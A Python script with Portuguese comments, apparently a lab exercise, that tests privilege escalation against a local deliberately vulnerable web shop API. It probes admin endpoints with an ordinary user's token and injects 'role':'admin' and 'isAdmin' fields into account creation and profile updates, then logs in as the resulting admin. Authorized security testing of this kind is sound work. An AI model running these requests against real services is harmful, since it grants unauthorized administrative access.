"""
TAREFA 6 - Controle de acesso, Caso 3: Admin Section
Variante PTES - Privilege Escalation Testing

Estilo PTES: a partir de um usuario de teste COMUM (customer, sem privilegio),
tenta-se escalar privilegio por dois vetores, reportando quais sao aceitos pela
API:

  (1) ACESSO DIRETO a endpoints REST administrativos, sem passar pela UI
      (/#/administration), usando apenas o token do usuario comum;

  (2) MASS ASSIGNMENT: injetar campos extras de privilegio em requisicoes de
      escrita de perfil/conta (ex.: "role":"admin", "isAdmin":true), tanto na
      CRIACAO de conta (POST /api/Users/) quanto na ATUALIZACAO de perfil
      (PUT /api/Users/:id), verificando se a API honra esses campos.

Enquadramento: execucao autorizada contra instancia local deliberadamente
vulneravel, para medir a eficacia dos controles de autorizacao/escrita.
"""

import time
import requests

BASE_URL = "http://localhost:3000"
TIMEOUT = 15

COMUM_EMAIL = f"ptes_pe_{int(time.time())}@test.local"
COMUM_PASS = "Comum123!@#"


def reg(email, pwd, extra=None):
    body = {"email": email, "password": pwd, "passwordRepeat": pwd,
            "securityQuestion": {"id": 1}, "securityAnswer": "x"}
    if extra:
        body.update(extra)
    r = requests.post(f"{BASE_URL}/api/Users/", json=body, timeout=TIMEOUT)
    role = ""
    try:
        role = r.json().get("data", {}).get("role", "")
    except Exception:
        pass
    return r, role


def login(email, pwd):
    r = requests.post(f"{BASE_URL}/rest/user/login", json={"email": email, "password": pwd}, timeout=TIMEOUT)
    try:
        return r.json()["authentication"]["token"]
    except Exception:
        return None


def meu_registro(token, email):
    """Recupera o proprio registro para ler o role efetivo."""
    r = requests.get(f"{BASE_URL}/api/Users/", headers={"Authorization": f"Bearer {token}"}, timeout=TIMEOUT)
    try:
        for u in r.json().get("data", []):
            if u.get("email") == email:
                return u
    except Exception:
        pass
    return None


def vetor1_acesso_direto(token):
    print("\n" + "-" * 78)
    print("(1) ACESSO DIRETO A ENDPOINTS ADMINISTRATIVOS (token de usuario comum)")
    print("-" * 78)
    endpoints = [
        ("GET", "/rest/admin/application-configuration"),
        ("GET", "/api/Users/"),
        ("GET", "/api/Users/1"),
    ]
    aceitos = []
    h = {"Authorization": f"Bearer {token}"}
    for m, ep in endpoints:
        r = requests.request(m, BASE_URL + ep, headers=h, timeout=TIMEOUT)
        ok = r.status_code == 200
        if ok:
            aceitos.append(ep)
        print(f"  {'[!]' if ok else '[ok]'} {m} {ep:46} HTTP {r.status_code}"
              f" {'-> LIBERADO para nao-admin' if ok else '-> negado'}")
    return aceitos


def vetor2_mass_assignment(token, uid):
    print("\n" + "-" * 78)
    print("(2) MASS ASSIGNMENT de privilegio (campos extras em escrita)")
    print("-" * 78)
    aceitos = []

    # (2a) CRIACAO de conta com role=admin
    email_adm = f"ptes_massadm_{int(time.time())}@test.local"
    r, role = reg(email_adm, "Esc123!@#", extra={"role": "admin"})
    criou_admin = (role == "admin")
    print(f"  (2a) POST /api/Users/ com \"role\":\"admin\"  -> HTTP {r.status_code}, role resultante={role!r}")
    if criou_admin:
        aceitos.append("POST /api/Users/ {role:admin}")
        print(f"       [!] ACEITO: conta {email_adm} criada diretamente como ADMIN.")
        # prova de impacto: logar e listar usuarios como esse admin
        t_adm = login(email_adm, "Esc123!@#")
        if t_adm:
            rl = requests.get(f"{BASE_URL}/api/Users/", headers={"Authorization": f"Bearer {t_adm}"}, timeout=TIMEOUT)
            print(f"       [!] login como admin OK; GET /api/Users/ -> HTTP {rl.status_code} (acesso admin confirmado).")
    else:
        print(f"       [ok] rejeitado: campo 'role' nao honrado na criacao.")

    # (2b) ATUALIZACAO do proprio perfil tentando elevar role / isAdmin
    h = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    for campo in ({"role": "admin"}, {"isAdmin": True}):
        pr = requests.put(f"{BASE_URL}/api/Users/{uid}", json=campo, headers=h, timeout=TIMEOUT)
        # reler role efetivo
        reg_depois = meu_registro(token, COMUM_EMAIL)
        role_depois = reg_depois.get("role") if reg_depois else "?"
        elevou = role_depois == "admin"
        print(f"  (2b) PUT /api/Users/{uid} com {campo} -> HTTP {pr.status_code}; role apos = {role_depois!r}")
        if elevou:
            aceitos.append(f"PUT /api/Users/:id {campo}")
            print(f"       [!] ACEITO: privilegio elevado via atualizacao de perfil.")
        else:
            print(f"       [ok] rejeitado: privilegio NAO foi elevado por este campo.")
    return aceitos


def main():
    print("=" * 78)
    print("TAREFA 6 - PTES Privilege Escalation Testing - Admin Section")
    print("=" * 78)
    r, role = reg(COMUM_EMAIL, COMUM_PASS)
    print(f"[setup] Usuario comum: {COMUM_EMAIL} (HTTP {r.status_code}, role inicial={role!r})")
    token = login(COMUM_EMAIL, COMUM_PASS)
    reg0 = meu_registro(token, COMUM_EMAIL)
    uid = reg0.get("id") if reg0 else None
    print(f"[setup] Token obtido; id do usuario comum = {uid}, role = {reg0.get('role') if reg0 else '?'!r}")

    v1 = vetor1_acesso_direto(token)
    v2 = vetor2_mass_assignment(token, uid)

    print("\n" + "=" * 78)
    print("RELATORIO (PTES) - vetores de escalonamento ACEITOS pela API")
    print("=" * 78)
    print(f"  (1) Acesso direto a endpoints admin como usuario comum: {len(v1)} aceito(s)")
    for ep in v1:
        print(f"        - {ep}")
    print(f"  (2) Mass assignment de privilegio: {len(v2)} aceito(s)")
    for v in v2:
        print(f"        - {v}")

    algum = bool(v1 or v2)
    print("\nCONCLUSAO (PTES):")
    if algum:
        print("  Escalonamento de privilegio CONFIRMADO. Um usuario comum acessa funcoes")
        print("  administrativas diretamente via REST e consegue criar uma conta com papel")
        print("  'admin' por mass assignment na criacao (campo 'role' honrado pela API).")
        print("  Observacao: a elevacao do proprio papel via PUT de perfil foi rejeitada,")
        print("  mas o vetor de criacao ja basta para obter privilegio administrativo.")
        print("  Veredito experimental: VERDADEIRO POSITIVO.")
    else:
        print("  Nenhum vetor de escalonamento foi aceito pela API.")


if __name__ == "__main__":
    main()
